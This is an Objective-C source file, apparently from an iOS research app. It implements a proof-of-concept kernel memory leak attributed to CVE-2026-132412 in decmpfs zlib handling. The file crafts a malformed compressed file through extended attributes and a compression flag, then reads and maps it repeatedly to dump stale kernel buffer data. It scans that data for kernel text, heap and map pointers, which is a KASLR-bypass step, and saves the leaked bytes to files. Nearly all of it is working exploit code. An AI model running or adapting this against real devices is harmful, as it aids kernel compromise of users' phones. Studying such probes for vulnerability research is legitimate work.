// ProbeDecmpfs.m
//
// CVE-2026-132412 — AppleFSCompressionTypeZlib is missing the per-chunk output
// size validation (fixed in iOS 27.2; this device is 27.0.1).
//
// The file is a decmpfs "type 10" (Stored) file backed by a ResourceFork with
// two chunks: chunk0 decompresses to 16 bytes (short), chunk1 to a full 64 KiB.
// did_read (65552) covers both assumed windows, so the zero fill only touches
// chunk1 and the unwritten tail of chunk0's 64 KiB output window — bytes the
// 128 KiB output buffer held before — is returned to userspace.
//
// Everything stays inside this app's own container; only open/fsetxattr/
// fchflags/mmap/madvise/msync/read are used.

#import <Foundation/Foundation.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdint.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <sys/xattr.h>
#import "ProbeLog.h"
#import "Probes.h"

#define DEC_CHUNK 65536u
#define DEC_SIZE  (2u * DEC_CHUNK)
#define DEC_LOOPS 64

static uint8_t g_rsrc[12 + 17 + 1 + DEC_CHUNK];
static uint8_t g_readbuf[DEC_SIZE];

static NSString *DecDocs(void) {
    NSArray *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    return d.firstObject ?: NSTemporaryDirectory();
}

// Classify a leaked qword against the iOS 27 arm64 kernel VA layout we
// observed in the panic log:
//   0xfffffff0........  static text/data (KASLR-shifted)
//   0xffffffde........  heap: thread stacks, kalloc
//   0xfffffe00........  kernel map
static int DecPtrClass(uint64_t q) {
    if (q >= 0xfffffff000000000ULL && q < 0xfffffff200000000ULL) return 1;
    if (q >= 0xffffffde00000000ULL && q < 0xfffffff000000000ULL) return 2;
    if (q >= 0xfffffe0000000000ULL && q < 0xffffffe000000000ULL) return 3;
    return 0;
}

void ProbeDecmpfs(void) {
    NSString *docs = DecDocs();
    NSString *path = [docs stringByAppendingPathComponent:@"decmpfs_leak.bin"];
    const char *p = path.fileSystemRepresentation;

    [[ProbeLog shared] log:@"decmpfs: start path=%@", path];

    // ---- build the malformed compressed file --------------------------------
    // header: magic "cmpf" LE, type 10, uncompressed_size 131072
    uint8_t hdr[16] = { 'f','p','m','c', 10,0,0,0, 0x00,0x00,0x02,0x00, 0,0,0,0 };

    uint32_t table[3] = { 12, 12 + 17, (uint32_t)sizeof(g_rsrc) };
    memcpy(g_rsrc, table, sizeof(table));
    g_rsrc[12] = 0xCC; memset(g_rsrc + 13, 0xAA, 16);
    g_rsrc[29] = 0xCC; memset(g_rsrc + 30, 0xBB, DEC_CHUNK);
    [[ProbeLog shared] log:@"decmpfs: rsrc size=%zu table={12,29,%zu}",
        sizeof(g_rsrc), sizeof(g_rsrc)];

    unlink(p);
    int fd = open(p, O_CREAT | O_TRUNC | O_RDWR, 0644);
    if (fd < 0) {
        [[ProbeLog shared] log:@"decmpfs: open fail errno=%d(%s)", errno, strerror(errno)];
        return;
    }

    errno = 0;
    int r1 = fsetxattr(fd, "com.apple.decmpfs", hdr, sizeof(hdr), 0, 0);
    int e1 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(decmpfs) -> %d errno=%d(%s)", r1, e1, strerror(e1)];

    errno = 0;
    int r2 = fsetxattr(fd, "com.apple.ResourceFork", g_rsrc, sizeof(g_rsrc), 0, 0);
    int e2 = errno;
    [[ProbeLog shared] log:@"decmpfs: fsetxattr(ResourceFork) -> %d errno=%d(%s)", r2, e2, strerror(e2)];

    errno = 0;
    int r3 = fchflags(fd, 0x20); /* UF_COMPRESSED */
    int e3 = errno;
    [[ProbeLog shared] log:@"decmpfs: fchflags(UF_COMPRESSED) -> %d errno=%d(%s)", r3, e3, strerror(e3)];

    if (r1 != 0 || r2 != 0 || r3 != 0) {
        [[ProbeLog shared] log:@"decmpfs: SETUP FAILED (xattr/flags not permitted) — stop"];
        close(fd);
        return;
    }
    close(fd);

    // ---- read() probe (patched systems return 0 / EINVAL) -------------------
    fd = open(p, O_RDONLY);
    if (fd < 0) { [[ProbeLog shared] log:@"decmpfs: reopen fail errno=%d", errno]; return; }
    errno = 0;
    ssize_t rn = read(fd, g_readbuf, sizeof(g_readbuf));
    int re = errno;
    [[ProbeLog shared] log:@"decmpfs: read(%u) -> %zd errno=%d(%s)%s",
        DEC_SIZE, rn, re, strerror(re), (rn <= 0) ? "  PATCHED-or-rejected" : "  DECODER-ACCEPTED"];
    if (rn <= 0) {
        close(fd);
        [[ProbeLog shared] log:@"decmpfs: done (no leak on this build)"];
        return;
    }

    // ---- mmap + repeated leak ------------------------------------------------
    uint8_t *m = mmap(NULL, DEC_SIZE, PROT_READ, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) {
        [[ProbeLog shared] log:@"decmpfs: mmap fail errno=%d", errno];
        close(fd);
        return;
    }

    uint64_t best_nz = 0;
    int best_i = -1;
    uint64_t kern_total = 0;
    int saved = 0;

    // first value seen per class, for the log
    uint64_t first_s = 0, first_h = 0, first_k = 0;

    for (int it = 0; it < DEC_LOOPS; it++) {
        madvise(m, DEC_SIZE, MADV_WILLNEED);
        volatile uint8_t touch = m[DEC_CHUNK];
        (void)touch;

        const uint8_t *leak = m + 16;       // chunk0 wrote 16 bytes only
        size_t n = DEC_CHUNK - 16;
        uint64_t nz = 0, cs = 0, ch = 0, ck = 0;
        for (size_t k = 0; k < n; k++) if (leak[k]) nz++;
        for (size_t k = 0; k + 8 <= n; k += 8) {
            uint64_t q; memcpy(&q, leak + k, 8);
            int c = DecPtrClass(q);
            if (c == 1) { cs++; if (!first_s) first_s = q; }
            else if (c == 2) { ch++; if (!first_h) first_h = q; }
            else if (c == 3) { ck++; if (!first_k) first_k = q; }
        }

        int sanity_aa = (m[0] == 0xAA && m[1] == 0xAA && m[15] == 0xAA);
        int sanity_bb = (m[DEC_CHUNK + 1] == 0xBB);
        int own_fill = (leak[0] == 0xBB && leak[1] == 0xBB && leak[2] == 0xBB && leak[3] == 0xBB);

        [[ProbeLog shared] log:@"decmpfs: it=%d nz=%llu s=%llu h=%llu km=%llu aa=%d bb=%d head=%08x",
            it, (unsigned long long)nz, (unsigned long long)cs, (unsigned long long)ch,
            (unsigned long long)ck, sanity_aa, sanity_bb,
            (unsigned)(leak[0] | leak[1]<<8 | leak[2]<<16 | leak[3]<<24)];

        if (cs && !first_s) first_s = 0;
        if ((int)nz > (int)best_nz) { best_nz = nz; best_i = it; }

        // Keep rounds that are neither our own 0xBB fill nor empty.
        if (!own_fill && nz > 256 && saved < 10) {
            NSString *fn = [NSString stringWithFormat:@"leak_%02d.bin", it];
            NSData *d = [NSData dataWithBytes:leak length:n];
            if ([d writeToFile:[docs stringByAppendingPathComponent:fn] atomically:YES]) saved++;
        }
        kern_total += cs + ch + ck;

        msync(m, DEC_SIZE, MS_INVALIDATE);   // evict; next loop decodes again
    }

    [[ProbeLog shared] log:@"decmpfs: summary loops=%d best_nz=%llu at it=%d kernptr_total=%llu saved=%d",
        DEC_LOOPS, (unsigned long long)best_nz, best_i, (unsigned long long)kern_total, saved];
    [[ProbeLog shared] log:@"decmpfs: first_s=0x%016llx first_h=0x%016llx first_k=0x%016llx",
        (unsigned long long)first_s, (unsigned long long)first_h, (unsigned long long)first_k];

    munmap(m, DEC_SIZE);
    close(fd);
    [[ProbeLog shared] log:@"decmpfs: done"];
}
